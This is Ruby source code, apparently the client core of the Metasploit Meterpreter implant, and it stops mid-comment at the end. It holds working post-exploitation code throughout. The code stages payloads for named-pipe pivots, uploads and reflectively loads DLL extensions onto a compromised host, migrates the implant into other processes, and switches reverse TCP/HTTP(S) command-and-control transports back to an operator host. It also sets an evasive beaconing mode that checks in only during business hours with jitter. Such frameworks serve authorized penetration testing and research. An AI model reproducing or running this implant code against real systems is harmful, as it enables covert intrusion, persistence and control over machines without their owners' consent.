# -*- coding: binary -*-

require 'rex/post/meterpreter/packet'
require 'rex/post/meterpreter/core_ids'
require 'rex/post/meterpreter/extension'
require 'rex/post/meterpreter/extension_mapper'
require 'rex/post/meterpreter/client'
require 'uri'

# certificate hash checking
require 'rex/socket/x509_certificate'

# parsing of Malleable C2 profiles for transport_add / transport_change
require 'msf/core/payload/malleable_c2'
require 'rex/post/meterpreter/migration'

require 'openssl'

module Rex
module Post
module Meterpreter

###
#
# This class is responsible for providing the interface to the core
# client-side meterpreter API which facilitates the loading of extensions
# and the interaction with channels.
#
#
###
class ClientCore < Extension
  
  METERPRETER_TRANSPORT_TCP   = 0
  METERPRETER_TRANSPORT_HTTP  = 1
  METERPRETER_TRANSPORT_HTTPS = 2

  VALID_TRANSPORTS = {
      'reverse_tcp'   => METERPRETER_TRANSPORT_TCP,
      'reverse_http'  => METERPRETER_TRANSPORT_HTTP,
      'reverse_https' => METERPRETER_TRANSPORT_HTTPS,
      'bind_tcp'      => METERPRETER_TRANSPORT_TCP
  }

  include Rex::Payloads::Meterpreter::UriChecksum

  def self.extension_id
    EXTENSION_ID_CORE
  end

  #
  # Initializes the 'core' portion of the meterpreter client commands.
  #
  def initialize(client)
    super(client, 'core')
  end

  ##
  #
  # Core commands
  #
  ##

  #
  # create a named pipe pivot
  #
  def create_named_pipe_pivot(opts)
    request = Packet.create_request(COMMAND_ID_CORE_PIVOT_ADD)
    request.add_tlv(TLV_TYPE_PIVOT_NAMED_PIPE_NAME, opts[:pipe_name])


    c = Class.new(::Msf::Payload)
    c.include(::Msf::Payload::Stager)
    c.include(::Msf::Payload::TransportConfig)

    # Include the appropriate reflective dll injection module for the target process architecture...
    # Used to generate a reflective DLL when migrating. This is yet another
    # argument for moving the meterpreter client into the Msf namespace.
    if opts[:arch] == ARCH_X86
      c.include(::Msf::Payload::Windows::MeterpreterLoader)
    elsif opts[:arch] == ARCH_X64
      c.include(::Msf::Payload::Windows::MeterpreterLoader_x64)
    end

    stage_opts = {
      force_write_handle: true,
      datastore: {
        'PIPEHOST' => opts[:pipe_host],
        'PIPENAME' => opts[:pipe_name]
      }
    }

    stager = c.new()

    stage_opts[:transport_config] = [stager.transport_config_reverse_named_pipe(stage_opts)]
    stage = stager.stage_payload(stage_opts)

    request.add_tlv(TLV_TYPE_PIVOT_STAGE_DATA, stage)

    self.client.send_request(request)
  end

  #
  # Get a list of loaded commands for the given extension.
  #
  # @param [String, Integer] extension Either the extension name or the extension ID to load the commands for.
  #
  # @return [Array<Integer>] An array of command IDs that are supported by the specified extension.
  def get_loaded_extension_commands(extension)
    request = Packet.create_request(COMMAND_ID_CORE_ENUMEXTCMD)

    # handle 'core' as a special case since it's not a typical extension
    extension = EXTENSION_ID_CORE if extension == 'core'
    extension = Rex::Post::Meterpreter::ExtensionMapper.get_extension_id(extension) unless extension.is_a? Integer
    request.add_tlv(TLV_TYPE_UINT,   extension)
    request.add_tlv(TLV_TYPE_LENGTH, COMMAND_ID_RANGE)

    begin
      response = self.client.send_packet_wait_response(request, self.client.response_timeout)
    rescue
      # In the case where orphaned shells call back with OLD copies of the meterpreter
      # binaries, we end up with a case where this fails. So here we just return the
      # empty list of supported commands.
      return []
    end

    # No response?
    if response.nil?
      raise RuntimeError, 'No response was received to the core_enumextcmd request.', caller
    elsif response.result != 0
      # This case happens when the target doesn't support the core_enumextcmd message.
      # If this is the case, then we just want to ignore the error and return an empty
      # list. This will force the caller to load any required modules.
      return []
    end

    commands = []
    response.each(TLV_TYPE_UINT) { |c|
      commands << c.value
    }

    commands
  end

  # @return [Hash] Session expiry and the configured transports, active first
  def transport_list
    response = transport_list_response

    result = {
      :session_exp => response.get_tlv_value(TLV_TYPE_SESSION_EXPIRY),
      :transports  => []
    }

    response.each(TLV_TYPE_C2) { |transport| result[:transports] << transport_from_tlv(transport) }

    result
  end

  #
  # Set associated transport timeouts for the currently active transport.
  #
  def set_transport_timeouts(opts={})
    request = Packet.create_request(COMMAND_ID_CORE_TRANSPORT_SET_TIMEOUTS)

    if opts[:session_exp]
      request.add_tlv(TLV_TYPE_SESSION_EXPIRY, opts[:session_exp])
    end
    if opts[:comm_timeout]
      request.add_tlv(TLV_TYPE_C2_COMM_TIMEOUT, opts[:comm_timeout])
    end
    if opts[:retry_total]
      request.add_tlv(TLV_TYPE_C2_RETRY_TOTAL, opts[:retry_total])
    end
    if opts[:retry_wait]
      request.add_tlv(TLV_TYPE_C2_RETRY_WAIT, opts[:retry_wait])
    end

    response = client.send_request(request)

    {
      :session_exp  => response.get_tlv_value(TLV_TYPE_SESSION_EXPIRY),
      :comm_timeout => response.get_tlv_value(TLV_TYPE_C2_COMM_TIMEOUT),
      :retry_total  => response.get_tlv_value(TLV_TYPE_C2_RETRY_TOTAL),
      :retry_wait   => response.get_tlv_value(TLV_TYPE_C2_RETRY_WAIT)
    }
  end

  #
  # Loads a library on the remote meterpreter instance.  This method
  # supports loading both extension and non-extension libraries and
  # also supports loading libraries from memory or disk depending
  # on the flags that are specified
  #
  # Supported flags:
  #
  #	LibraryFilePath
  #		The path to the library that is to be loaded
  #
  #	LibraryFileImage
  #		Binary object containing the library to be loaded
  #		(can be used instead of LibraryFilePath)
  #
  #	TargetFilePath
  #		The target library path when uploading
  #
  #	UploadLibrary
  #		Indicates whether or not the library should be uploaded
  #
  #	SaveToDisk
  #		Indicates whether or not the library should be saved to disk
  #		on the remote machine
  #
  #	Extension
  #		Indicates whether or not the library is a meterpreter extension
  #
  def load_library(opts)
    library_path = opts['LibraryFilePath']
    library_image = opts['LibraryFileImage']
    target_path  = opts['TargetFilePath']
    load_flags   = LOAD_LIBRARY_FLAG_LOCAL

    # No library path, no cookie.
    if library_path.nil? && library_image.nil?
      raise ArgumentError, 'No library file path or image was supplied', caller
    end

    # Set up the proper loading flags
    if opts['UploadLibrary']
      load_flags &= ~LOAD_LIBRARY_FLAG_LOCAL
    end
    if opts['SaveToDisk']
      load_flags |= LOAD_LIBRARY_FLAG_ON_DISK
    end
    if opts['Extension']
      load_flags |= LOAD_LIBRARY_FLAG_EXTENSION
    end

    # Create a request packet
    request = Packet.create_request(COMMAND_ID_CORE_LOADLIB)

    # If we must upload the library, do so now
    if (load_flags & LOAD_LIBRARY_FLAG_LOCAL) != LOAD_LIBRARY_FLAG_LOCAL
      if library_image.nil?
        # Caller did not provide the image, load it from the path
        library_image = ''

        ::File.open(library_path, 'rb') { |f|
          library_image = f.read
        }
      end

      if library_image
        decrypted_library_image = ::MetasploitPayloads::Crypto.decrypt(ciphertext: library_image)
        request.add_tlv(TLV_TYPE_DATA, decrypted_library_image, false, client.capabilities[:zlib])
      else
        raise RuntimeError, "Failed to serialize library #{library_path}.", caller
      end

      # If it's an extension we're dealing with, rename the library
      # path of the local and target so that it gets loaded with a random
      # name
      if opts['Extension']
        if client.binary_suffix and client.binary_suffix.size > 1
          /(.*)\.(.*)/.match(library_path)
          suffix = $2
        elsif client.binary_suffix.size == 1
          suffix = client.binary_suffix[0]
        else
          suffix = client.binary_suffix
        end

        library_path = "ext#{rand(1000000)}.#{suffix}"
        target_path  = "/tmp/#{library_path}"
      end
    end

    # Add the base TLVs
    request.add_tlv(TLV_TYPE_LIBRARY_PATH, library_path)
    request.add_tlv(TLV_TYPE_FLAGS, load_flags)

    if !target_path.nil?
      request.add_tlv(TLV_TYPE_TARGET_PATH, target_path)
    end

    # Transmit the request and wait the default timeout seconds for a response
    response = self.client.send_packet_wait_response(request, self.client.response_timeout)

    # No response?
    if response.nil?
      raise RuntimeError, 'No response was received to the core_loadlib request.', caller
    elsif response.result != 0
      raise RuntimeError, "The core_loadlib request failed with result: #{response.result}.", caller
    end

    commands = []
    response.each(TLV_TYPE_UINT) { |c|
      commands << c.value
    }

    commands
  end

  #
  # Loads a meterpreter extension on the remote server instance and
  # initializes the client-side extension handlers.
  #
  # @param [String] mod The extension that should be loaded.
  # @param [Hash] opts The options with which to load the extension.
  # @option opts [String] LoadFromDisk Indicates that the library should be
  #   loaded from disk, not from memory on the remote machine.
  #
  # @raise [RuntimeError] An exception is raised if the extension could not be
  #   loaded.
  #
  # @return [true] This always returns true or raises an exception.
  def use(mod, opts = { })
    if mod.nil?
      raise RuntimeError, "No modules were specified", caller
    end

    modnameprovided = mod
    suffix = nil
    if not client.binary_suffix
      suffix = ''
    elsif client.binary_suffix.size > 1
      client.binary_suffix.each { |s|
        if (mod =~ /(.*)\.#{s}/ )
          mod = $1
          suffix = s
          break
        end
      }
    else
      suffix = client.binary_suffix.first
    end

    # Query the remote instance to see if commands for the extension are
    # already loaded
    commands = get_loaded_extension_commands(mod.downcase)

    # This check is important to keep compatibility with Mettle:
    # Mettle is the only meterpreter that has stdapi functions embedded in the metsrv.
    # Double-loading of extensions is prevented by the lib/rex/post/meterpreter/ui/console/command_dispatcher/core.rb line: 1195
    # However we need to add more flexibility here to allow users loading the split of stdapi in Windows Meterpreter. 
    # reference: https://github.com/rapid7/metasploit-framework/pull/19975
    # So here we are actively preventing loading of stdapi if some commands for that extension are already loaded.
    # So we will not load stdapi if:
    # - we are running mettle (which has by default those command registered)
    # - we are running windows meterpreter with one of the stdapi namespace loaded (stdapi_net, stdapi_fs.... etc). 
    #   partial loading of the other namespace is still possible, we can load stdapi_net and stdapi_fs later.
    
    skip_loading = commands.length > 0 && !mod.downcase.start_with?('stdapi_')
    unless skip_loading
      image = nil
      path = nil
      # If client.sys isn't setup, it's a Windows meterpreter
      if client.respond_to?(:sys) && !client.sys.config.sysinfo['BuildTuple'].blank?
        # Query the payload gem directly for the extension image
        begin
          image = MetasploitPayloads::Mettle.load_extension(client.sys.config.sysinfo['BuildTuple'], mod.downcase, suffix)
        rescue MetasploitPayloads::Mettle::NotFoundError => e
          elog(e)
          image = nil
        end
      else
        # Get us to the installation root and then into data/meterpreter, where
        # the file is expected to be
        modname = "ext_server_#{mod.downcase}"
        begin
          path = MetasploitPayloads.meterpreter_path(modname, suffix, debug: client.debug_build)
        rescue ::StandardError => e
          elog(e)
          path = nil
        end

        if opts['ExtensionPath']
          path = ::File.expand_path(opts['ExtensionPath'])
        end
      end

      if path.nil? and image.nil?
        error = Rex::Post::Meterpreter::ExtensionLoadError.new(name: mod.downcase)
        if Rex::Post::Meterpreter::ExtensionMapper.get_extension_names.include?(mod.downcase)
          raise error, "The \"#{mod.downcase}\" extension is not supported by this Meterpreter type (#{client.session_type})", caller
        else
          raise error, "No module of the name #{modnameprovided} found", caller
        end
      end

      # Load the extension DLL
      commands = load_library(
          'LibraryFilePath'  => path,
          'LibraryFileImage' => image,
          'UploadLibrary'    => true,
          'Extension'        => true,
          'SaveToDisk'       => opts['LoadFromDisk'])
    end
    # wire the commands into the client
    client.add_extension(mod, commands)

    return true
  end

  #
  # Set the UUID on the target session.
  #
  def set_uuid(uuid)
    request = Packet.create_request(COMMAND_ID_CORE_SET_UUID)
    request.add_tlv(TLV_TYPE_UUID, uuid.to_raw)

    client.send_request(request)

    true
  end

  #
  # Set the session GUID on the target session.
  #
  def set_session_guid(guid)
    request = Packet.create_request(COMMAND_ID_CORE_SET_SESSION_GUID)
    request.add_tlv(TLV_TYPE_SESSION_GUID, guid)

    client.send_request(request)

    true
  end

  #
  # Get the session GUID from the target session.
  #
  def get_session_guid(timeout=nil)
    request = Packet.create_request(COMMAND_ID_CORE_GET_SESSION_GUID)

    args = [request]
    args << timeout if timeout

    response = client.send_request(*args)

    response.get_tlv_value(TLV_TYPE_SESSION_GUID)
  end

  #
  # Get the machine ID from the target session.
  #
  def machine_id(timeout=nil)
    request = Packet.create_request(COMMAND_ID_CORE_MACHINE_ID)

    args = [request]
    args << timeout if timeout

    response = client.send_request(*args)

    mid = response.get_tlv_value(TLV_TYPE_MACHINE_ID)

    # Normalise the format of the incoming machine id so that it's consistent
    # regardless of case and leading/trailing spaces. This means that the
    # individual meterpreters don't have to care.

    # Note that the machine ID may be blank or nil and that is OK
    Rex::Text.md5(mid.to_s.downcase.strip)
  end

  #
  # Get the current native arch from the target session.
  #
  def native_arch(timeout=nil)
    # Not all meterpreter implementations support this
    request = Packet.create_request(COMMAND_ID_CORE_NATIVE_ARCH)

    args = [ request ]
    args << timeout if timeout

    response = client.send_request(*args)

    response.get_tlv_value(TLV_TYPE_STRING)
  end

  #
  # Remove a transport from the session based on the provided options.
  #
  def transport_remove(opts={})
    request = transport_prepare_request(COMMAND_ID_CORE_TRANSPORT_REMOVE, opts)

    return false unless request

    client.send_request(request)

    return true
  end

  #
  # Add a transport to the session based on the provided options.
  #
  def transport_add(opts={})
    request = transport_prepare_request(COMMAND_ID_CORE_TRANSPORT_ADD, opts)

    return false unless request

    client.send_request(request)

    return true
  end

  #
  # Change the currently active transport on the session.
  #
  def transport_change(opts={})
    request = transport_prepare_request(COMMAND_ID_CORE_TRANSPORT_CHANGE, opts)

    return false unless request

    client.send_request(request)

    return true
  end

  #
  # Sleep the current session for the given number of seconds.
  #
  def transport_sleep(seconds)
    return false if seconds == 0

    request = Packet.create_request(COMMAND_ID_CORE_TRANSPORT_SLEEP)

    # we're reusing the comms timeout setting here instead of
    # creating a whole new TLV value
    request.add_tlv(TLV_TYPE_C2_COMM_TIMEOUT, seconds)
    client.send_request(request)
    return true
  end

  #
  # Sample the target's wall clock. Returns a hash suitable for
  # {Rex::Post::Meterpreter::Client#target_time_sample=}, or nil if the
  # payload doesn't support the command.
  #
  # @return [Hash{Symbol=>Numeric}, nil]
  #   * :target_unix_ts     - target's UTC seconds since epoch
  #   * :target_local_ts    - target's wall-clock seconds since epoch (as if local were UTC)
  #   * :utc_offset         - target_local_ts - target_unix_ts
  #   * :sampled_at         - operator-local Time when the sample was taken
  #
  def get_target_time
    request = Packet.create_request(COMMAND_ID_CORE_GET_TARGET_TIME)
    response = client.send_request(request)
    utc_ts   = response.get_tlv_value(TLV_TYPE_TARGET_UNIX_TS)
    local_ts = response.get_tlv_value(TLV_TYPE_TARGET_LOCAL_UNIX_TS)
    return nil unless utc_ts && local_ts

    {
      target_unix_ts:  utc_ts,
      target_local_ts: local_ts,
      utc_offset:      local_ts - utc_ts,
      sampled_at:      ::Time.now
    }
  rescue Rex::Post::Meterpreter::RequestError
    nil
  end

  #
  # Enable or disable async mode on the implant.
  # When enabled, the implant polls at the configured interval
  # and only during business hours.
  #
  # @param opts [Hash] configuration options
  # @option opts [Boolean] :enabled enable/disable async mode
  # @option opts [Integer] :poll_interval seconds between check-ins
  # @option opts [Integer] :jitter jitter percentage (0-99)
  # @option opts [Integer] :work_start business hours start (0-23)
  # @option opts [Integer] :work_end business hours end (0-24)
  # @option opts [Integer] :work_days bitmask of active days (bit0=Sun..bit6=Sat)
  # @return [Rex::Post::Meterpreter::Packet] response packet
  #
  def async_mode(opts = {})
    if opts[:enabled]
      config = {
        poll_interval: opts.fetch(:poll_interval, client.async_config[:poll_interval]).to_i,
        jitter: opts.fetch(:jitter, client.async_config[:jitter]).to_i,
        work_start: opts.fetch(:work_start, client.async_config[:work_start]).to_i,
        work_end: opts.fetch(:work_end, client.async_config[:work_end]).to_i,
        work_days: opts.fetch(:work_days, client.async_config[:work_days]).to_i
      }
      validation_error = client.async_config_validation_error(config)
      raise ArgumentError, validation_error.delete_suffix('.') if validation_error

      opts = opts.merge(config)
    end

    request = Packet.create_request(COMMAND_ID_CORE_ASYNC_MODE)
    request.add_tlv(TLV_TYPE_ASYNC_ENABLED, opts[:enabled])
    # Independent requests may already have replies queued on the target. Keep
    # them deliverable while switching new responses back to synchronous sends.
    request.add_tlv(TLV_TYPE_ASYNC_DRAIN, true) unless opts[:enabled]
    request.add_tlv(TLV_TYPE_ASYNC_POLL_INTERVAL, opts[:poll_interval]) if opts[:poll_interval]
    request.add_tlv(TLV_TYPE_ASYNC_POLL_JITTER, opts[:jitter]) if opts[:jitter]
    request.add_tlv(TLV_TYPE_ASYNC_WORK_START, opts[:work_start]) if opts[:work_start]
    request.add_tlv(TLV_TYPE_ASYNC_WORK_END, opts[:work_end]) if opts[:work_end]
    request.add_tlv(TLV_TYPE_ASYNC_WORK_DAYS, opts[:work_days]) if opts[:work_days]
    response = client.send_request(request)
    client.async_mode_enabled = response.get_tlv_value(TLV_TYPE_ASYNC_ENABLED)

    if client.async_mode_enabled
      client.async_config.merge!(opts.select { |key, value| !value.nil? && key != :enabled })
    else
      client.async_lease_enabled = false
    end

    response
  end

  # Acquire, renew, or release a rapid-poll lease for one async job.
  def async_lease(enabled:, ttl:, timeout: client.response_timeout, wait: true)
    request = Packet.create_request(COMMAND_ID_CORE_ASYNC_LEASE)
    request.add_tlv(TLV_TYPE_ASYNC_LEASE_ENABLED, enabled)
    request.add_tlv(TLV_TYPE_ASYNC_LEASE_TTL, ttl)
    unless wait
      client.send_packet(request)
      client.async_lease_enabled = false
      return false
    end

    response = client.send_request(request, timeout)
    lease_enabled = response.get_tlv_value(TLV_TYPE_ASYNC_LEASE_ENABLED)
    lease_enabled ? client.async_lease_renewed(ttl) : client.async_lease_enabled = false
    lease_enabled
  end

  #
  # Change the active transport to the next one in the transport list.
  #
  def transport_next
    request = Packet.create_request(COMMAND_ID_CORE_TRANSPORT_NEXT)
    client.send_request(request)
    return true
  end

  #
  # Change the active transport to the previous one in the transport list.
  #
  def transport_prev
    request = Packet.create_request(COMMAND_ID_CORE_TRANSPORT_PREV)
    client.send_request(request)
    return true
  end

  #
  # Enable the SSL certificate has verificate
  #
  def enable_ssl_hash_verify
    # Not supported unless we have a socket with SSL enabled
    return nil unless self.client.sock.type? == 'tcp-ssl'

    request = Packet.create_request(COMMAND_ID_CORE_TRANSPORT_SETCERTHASH)

    hash = Rex::Text.sha1_raw(self.client.sock.sslctx.cert.to_der)
    request.add_tlv(TLV_TYPE_C2_CERT_HASH, hash)

    client.send_request(request)

    return hash
  end

  #
  # Disable the SSL certificate has verificate
  #
  def disable_ssl_hash_verify
    # Not supported unless we have a socket with SSL enabled
    return nil unless self.client.sock.type? == 'tcp-ssl'

    request = Packet.create_request(COMMAND_ID_CORE_TRANSPORT_SETCERTHASH)

    # send an empty request to disable it
    client.send_request(request)

    return true
  end

  #
  # Attempt to get the SSL hash being used for verificaton (if any).
  #
  # @return 20-byte sha1 hash currently being used for verification.
  #
  def get_ssl_hash_verify
    # Not supported unless we have a socket with SSL enabled
    return nil unless self.client.sock.type? == 'tcp-ssl'

    request = Packet.create_request(COMMAND_ID_CORE_TRANSPORT_GETCERTHASH)
    response = client.send_request(request)

    return response.get_tlv_value(TLV_TYPE_C2_CERT_HASH)
  end

  #
  # Migrates the meterpreter instance to the process specified
  # by pid.  The connection to the server remains established.
  # @param target_pid [Integer] Destination process ID
  # @param writable_dir [String, nil] Retained for compatibility with callers
  # @param opts [Hash] Migration options, including an optional :timeout
  # @return [Boolean] Whether the session completed migration
  #
  def migrate(target_pid, writable_dir = nil, opts = {})
    keepalive = client.send_keepalives
    client.send_keepalives = false

    begin
      target_process = nil
      current_process = nil

      # Load in the stdapi extension if not already present so we can determine the target pid architecture...
      client.core.use('stdapi') unless client.ext.aliases.include?('stdapi')

      current_pid = client.sys.process.getpid

      # Find the current and target process instances
      client.sys.process.processes.each do |process|
        if process['pid'] == target_pid
          target_process = process
        elsif process['pid'] == current_pid
          current_process = process
        end
      end

      # We cant migrate into a process that does not exist.
      unless target_process
        raise RuntimeError, 'Cannot migrate into non existent process', caller
      end

      # We cannot migrate into a process that we are unable to open.
      if client.platform == 'windows' && target_process['arch'].to_s.empty?
        raise RuntimeError, 'Cannot migrate into this process (insufficient privileges)', caller
      end

      # And we also cannot migrate into our own current process
      if current_pid == target_process['pid']
        raise RuntimeError, 'Cannot migrate into current process', caller
      end

      current_arch = current_process&.fetch('arch', nil)
      current_arch = client.arch if current_arch.to_s.empty?
      current_arch = normalize_migrate_arch(current_arch)
      target_arch = normalize_migrate_arch(target_process['arch'])
      validate_migrate_architectures!(current_arch, target_arch)

      transport = get_current_transport
      unless transport && transport[:url]
        raise RuntimeError, 'Unable to determine the current transport', caller
      end

      linux_migration = client.platform == 'linux'
      if linux_migration && transport[:migrate_technique] != MIGRATE_TECHNIQUE_LINUX_FORK_STUB
        raise RuntimeError, 'Mettle does not support the shared Linux migration injector; update the payload binary', caller
      end

      transport_type = migrate_transport(transport[:url]) if linux_migration
      if linux_migration && transport_type == :socket
        validate_linux_socket_migration_target!(current_process, target_process)
      end

      migration_uuid = client.payload_uuid
      if current_arch != target_arch
        migration_uuid = client.payload_uuid.dup
        migration_uuid.arch = target_arch
      end

      migrate_payload = generate_migrate_payload(
        target_process,
        transport: transport,
        payload_uuid: migration_uuid,
        session_guid: client.session_guid
      )
      migrate_stub = generate_migrate_stub(target_process, transport: transport)

      # Build the migration request
      request = Packet.create_request(COMMAND_ID_CORE_MIGRATE)
      request.add_tlv(TLV_TYPE_MIGRATE_PID, target_pid)
      request.add_tlv(TLV_TYPE_MIGRATE_PAYLOAD, migrate_payload, false, client.capabilities[:zlib])
      request.add_tlv(TLV_TYPE_MIGRATE_STUB, migrate_stub, false, client.capabilities[:zlib])
      request.add_tlv(TLV_TYPE_MIGRATE_ARCH, Migration::ARCHITECTURES.fetch(target_arch).fetch(:id))
      request.add_tlv(TLV_TYPE_MIGRATE_TECHNIQUE, MIGRATE_TECHNIQUE_LINUX_FORK_STUB) if linux_migration
      request.add_tlv(TLV_TYPE_UUID, migration_uuid.to_raw) if current_arch != target_arch

      # Send the migration request. Timeout can be specified by the caller, or set to a min
      # of 60 seconds.
      timeout = [(opts[:timeout] || 0), 60].max
      # Mettle waits for the child to initialize, then releases it only after
      # this response has drained. A failed injection leaves the source usable.
      client.send_request(request, timeout)

      client.payload_uuid.arch = target_arch if current_arch != target_arch

      # Post-migration the session doesn't have encryption any more.
      # Set the TLV key to nil to make sure that the old key isn't used
      # at all.
      client.tlv_enc_key = nil

      if client.passive_service
        # Sleep for 5 seconds to allow the full handoff, this prevents
        # the original process from stealing our loadlib requests
        ::IO.select(nil, nil, nil, 5.0) unless linux_migration
      elsif client.pivot_session.nil?
        # Prevent new commands from being sent while we finish migrating
        client.comm_mutex.synchronize do
          # Disable the socket request monitor
          client.monitor_stop

          ###
          # Now communicating with the new process
          ###

          # only renegotiate SSL if the session had support for it in the
          # first place!
          if client.supports_ssl?
            # If renegotiation takes longer than a minute, it's a pretty
            # good bet that migration failed and the remote side is hung.
            # Since we have the comm_mutex here, we *must* release it to
            # keep from hanging the packet dispatcher thread, which results
            # in blocking the entire process.
            begin
              Timeout.timeout(timeout) do
                # Renegotiate SSL over this socket
                client.swap_sock_ssl_to_plain
                client.swap_sock_plain_to_ssl
              end
            rescue ::Timeout::Error
              client.alive = false
              return false
            end
          end

          # Restart the socket monitor
          client.monitor_socket
        end
      end

      # Renegotiate TLV encryption on the migrated session
      secure

      if linux_migration && client.sys.process.getpid == current_pid
        raise RuntimeError, 'Mettle migration failed to hand off the session', caller
      end

      # Load all the extensions that were loaded in the previous instance (using the correct platform/binary_suffix)
      client.ext.aliases.each_key do |extension|
        client.core.use(extension)
      end

      true
    ensure
      client.send_keepalives = keepalive
    end
  end

  def secure
    client.tlv_enc_key = negotiate_tlv_encryption
  end

  #
  # Shuts the session down
  #
  def shutdown
    request  = Packet.create_request(COMMAND_ID_CORE_SHUTDOWN)

    if client.passive_service
      # If this is a HTTP/HTTPS session we need to wait a few seconds
      # otherwise the session may not receive the command before we
      # kill the handler. This could be improved by the server side
      # sending a reply to shutdown first.
      #
      wait = 10
      self.client.send_packet_wait_response(request, wait)
    else
      # If this is a standard TCP session, send and forget.
      self.client.send_packet(request)
    end
    true
  end

  #
  # Indicates if the given transport is a valid transport option.
  #
  def valid_transport?(transport)
    return false if transport.nil?
    VALID_TRANSPORTS.has_key?(transport.downcase)
  end

  #
  # Negotiates the use of encryption at the TLV level
  #
  def negotiate_tlv_encryption(timeout: client.comm_timeout)
    sym_key = nil
    is_weak_key = nil
    rsa_key = OpenSSL::PKey::RSA.new(2048)
    rsa_pub_key = rsa_key.public_key

    request = Packet.create_request(COMMAND_ID_CORE_NEGOTIATE_TLV_ENCRYPTION)
    request.add_tlv(TLV_TYPE_RSA_PUB_KEY, rsa_pub_key.to_der)

    begin
      response = client.send_request(request, timeout)
      key_enc = response.get_tlv_value(TLV_TYPE_ENC_SYM_KEY)
      key_type = response.get_tlv_value(TLV_TYPE_SYM_KEY_TYPE)
      key_length = { Packet::ENC_FLAG_AES128 => 16, Packet::ENC_FLAG_AES256 => 32 }[key_type]
      if key_enc
        key_dec_data = rsa_key.private_decrypt(key_enc, OpenSSL::PKey::RSA::PKCS1_PADDING)
        if !key_dec_data
          raise Rex::Post::Meterpreter::RequestError
        end
        sym_key = key_dec_data[0..key_length - 1]
        is_weak_key = false
        if key_dec_data.length > key_length
          key_dec_data = key_dec_data[key_length...]
          if key_dec_data.length > 0
            key_strength = key_dec_data[0]
            is_weak_key = key_strength != "\x00"
          end
        end
      else
        sym_key = response.get_tlv_value(TLV_TYPE_SYM_KEY)
      end
    rescue OpenSSL::PKey::RSAError, Rex::Post::Meterpreter::RequestError
      # 1) OpenSSL error may be due to padding issues (or something else)
      # 2) Request error probably means the request isn't supported, so fallback to plain
    end

    {
      key:  sym_key,
      type: key_type,
      weak_key?: is_weak_key
    }
  end

private

  def transport_list_response
    client.send_request(Packet.create_request(COMMAND_ID_CORE_TRANSPORT_LIST))
  end

  def transport_from_tlv(transport)
    {
      url: transport.get_tlv_value(TLV_TYPE_C2_URL),
      comm_timeout: transport.get_tlv_value(TLV_TYPE_C2_COMM_TIMEOUT),
      retry_total: transport.get_tlv_value(TLV_TYPE_C2_RETRY_TOTAL),
      retry_wait: transport.get_tlv_value(TLV_TYPE_C2_RETRY_WAIT),
      ua: transport.get_tlv_value(TLV_TYPE_C2_UA),
      proxy_host: transport.get_tlv_value(TLV_TYPE_C2_PROXY_URL),
      proxy_user: transport.get_tlv_value(TLV_TYPE_C2_PROXY_USER),
      proxy_pass: transport.get_tlv_value(TLV_TYPE_C2_PROXY_PASS),
      cert_hash: transport.get_tlv_value(TLV_TYPE_C2_CERT_HASH),
      custom_headers: transport.get_tlv_value(TLV_TYPE_C2_HEADERS),
      c2_uuid: transport.get_tlv_value(TLV_TYPE_C2_UUID)
    }
  end

  #
  # Get a reference to the currently active transport.
  #
  def get_current_transport
    response = transport_list_response
    transport = response.get_tlv(TLV_TYPE_C2)
    return unless transport

    transport_from_tlv(transport).merge(
      c2_tlv: transport,
      migrate_technique: response.get_tlv_value(TLV_TYPE_MIGRATE_TECHNIQUE)
    )
  end

  #
  # Generate a migrate stub that is specific to the current transport type and the
  # target process.
  #
  def generate_migrate_stub(target_process, transport:)
    stub = nil

    if client.platform == 'windows' && [ARCH_X86, ARCH_X64].include?(client.arch)
      c = Class.new(::Msf::Payload)

      if normalize_migrate_arch(target_process['arch']) == ARCH_X86
        c.include(::Msf::Payload::Windows::BlockApi)
        case transport[:url]
        when /^tcp/i
          c.include(::Msf::Payload::Windows::MigrateTcp)
        when /^pipe/i
          c.include(::Msf::Payload::Windows::MigrateNamedPipe)
        when /^http/i
          # Covers HTTP and HTTPS
          c.include(::Msf::Payload::Windows::MigrateHttp)
        end
      else
        c.include(::Msf::Payload::Windows::BlockApi_x64)
        case transport[:url]
        when /^tcp/i
          c.include(::Msf::Payload::Windows::MigrateTcp_x64)
        when /^pipe/i
          c.include(::Msf::Payload::Windows::MigrateNamedPipe_x64)
        when /^http/i
          # Covers HTTP and HTTPS
          c.include(::Msf::Payload::Windows::MigrateHttp_x64)
        end
      end

      stub = c.new.generate
    elsif client.platform == 'linux'
      c = Class.new(::Msf::Payload)
      c.include(::Msf::Payload::Linux::Migrate)
      stub = c.new('Platform' => 'linux', 'Arch' => normalize_migrate_arch(target_process['arch'])).generate
    else
      raise RuntimeError, "Unsupported session #{client.session_type}"
    end

    stub
  end

  def migrate_transport(url)
    case url
    when %r{\A(?:fd|tcp)://}i
      :socket
    when %r{\Ahttps?://}i
      :reconnect
    else
      raise RuntimeError, "Unsupported transport #{url}", caller
    end
  end

  def normalize_migrate_arch(arch)
    return ARCH_X64 if [ARCH_X64, ARCH_X86_64].include?(arch)
    return ARCH_X86 if arch == ARCH_X86

    arch
  end

  def validate_migrate_architectures!(current_arch, target_arch)
    supported_architectures = client.platform == 'linux' ? Migration::ARCHITECTURES.keys : [ARCH_X86, ARCH_X64]
    unless supported_architectures.include?(target_arch)
      raise RuntimeError, "Unsupported target architecture '#{target_arch}'", caller
    end

    if client.platform == 'linux' && current_arch != target_arch
      raise RuntimeError, "Mettle cannot migrate from #{current_arch} to #{target_arch}", caller
    end
  end

  def validate_linux_socket_migration_target!(current_process, target_process)
    source_user = current_process&.fetch('user', nil).to_s
    target_user = target_process['user'].to_s
    return if source_user.empty? || target_user.empty? || source_user == target_user

    raise RuntimeError, "Mettle cannot preserve the TCP transport when migrating from '#{source_user}' to '#{target_user}'; choose a process running as '#{source_user}'", caller
  end

  #
  # Helper function to prepare a transport request that will be sent to the
  # attached session.
  #
  def transport_prepare_request(command_id, opts={})
    unless valid_transport?(opts[:transport]) && opts[:lport]
      return nil
    end

    if opts[:transport].starts_with?('reverse')
      return false unless opts[:lhost]
    else
      # Bind shouldn't have lhost set
      opts[:lhost] = nil
    end

    transport = opts[:transport].downcase

    request = Packet.create_request(command_id)

    if opts[:session_exp]
      request.add_tlv(TLV_TYPE_SESSION_EXPIRY, opts[:session_exp])
    end

    scheme = transport.split('_')[1]
    url = "#{scheme}://#{opts[:lhost]}:#{opts[:lport]}"

    if opts[:luri] && opts[:luri].length > 0
      if opts[:luri][0] != '/'
        url << '/'
      end
      url << opts[:luri]
      if url[-1] == '/'
        url = url[0...-1]
      end
    end

    # When a Malleable C2 profile is supplied, start from its TLV (which carries
